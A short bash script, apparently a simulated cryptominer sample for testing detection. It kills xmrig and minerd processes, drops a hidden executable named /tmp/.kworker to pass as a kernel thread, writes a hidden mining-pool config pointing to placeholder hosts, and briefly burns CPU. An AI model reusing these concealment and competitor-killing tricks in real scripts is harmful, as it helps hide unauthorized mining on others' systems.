#!/usr/bin/env bash
nproc >/dev/null 2>&1
cat /proc/cpuinfo >/dev/null 2>&1
pkill -f "xmrig|minerd" 2>/dev/null || true
head -c 2048 /dev/urandom > "/tmp/.kworker" 2>/dev/null; chmod +x "/tmp/.kworker" 2>/dev/null
cat > "$HOME/.cache/.pool.json" <<EOF
{"url":"stratum+tcp://pool.invalid:3333","user":"4FAKEwalletFAKEaddressFAKE","pass":"x","cpu":true,"backend":"198.51.100.7"}
EOF
uname -a >/dev/null
timeout 2 bash -c "while :; do :; done" 2>/dev/null || true
echo "hashrate reported to 198.51.100.7" >/dev/null
